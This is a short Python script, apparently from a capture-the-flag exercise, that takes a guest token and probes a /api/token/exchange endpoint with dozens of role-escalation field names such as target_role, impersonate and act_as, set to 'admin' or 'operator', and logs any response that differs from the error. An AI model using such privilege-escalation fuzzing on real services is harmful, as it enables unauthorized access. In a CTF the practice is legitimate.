#!/usr/bin/env python3
"""Round-2 field names for /api/token/exchange (target_role/new_role/desired_role/...)."""
import sys, json, time
sys.path.insert(0, '/home/thinh/ctf/bypassctf/scratch/73')
import gw

FIELDS = ["target_role", "new_role", "desired_role", "to_role", "from_role", "request_role",
          "role_name", "token_role", "access_type", "requested_access", "requested_access_level",
          "access_role", "new_access", "desired_access", "target_access", "requested_audience",
          "target_audience", "audience_role", "token_kind", "token_class", "class", "grant_type",
          "requested_tier", "tier", "new_tier", "target_tier", "requested_level", "target_level",
          "desired_level", "assume", "impersonate", "act_as", "on_behalf_of"]

def main():
    st, hd, b = gw.http_post_json("/api/session", {})
    tok = json.loads(b)["guest_token"]
    time.sleep(0.6)
    for f in FIELDS:
        for val in ("operator", "oa", "admin"):
            st, hd, b = gw.http_post_json("/api/token/exchange", {"guest_token": tok, f: val})
            if not (st == 400 and b.strip() == b'{"error":"bad request"}'):
                print("DIFF", f, val, "=>", st, b[:300], flush=True)
            time.sleep(0.7)
    print("round1 done", flush=True)
    # same fields with token key
    for f in FIELDS:
        st, hd, b = gw.http_post_json("/api/token/exchange", {"token": tok, f: "operator"})
        if not (st == 400 and b.strip() == b'{"error":"bad request"}'):
            print("DIFF token", f, "=>", st, b[:300], flush=True)
        time.sleep(0.7)
    print("DONE", flush=True)

if __name__ == '__main__':
    main()
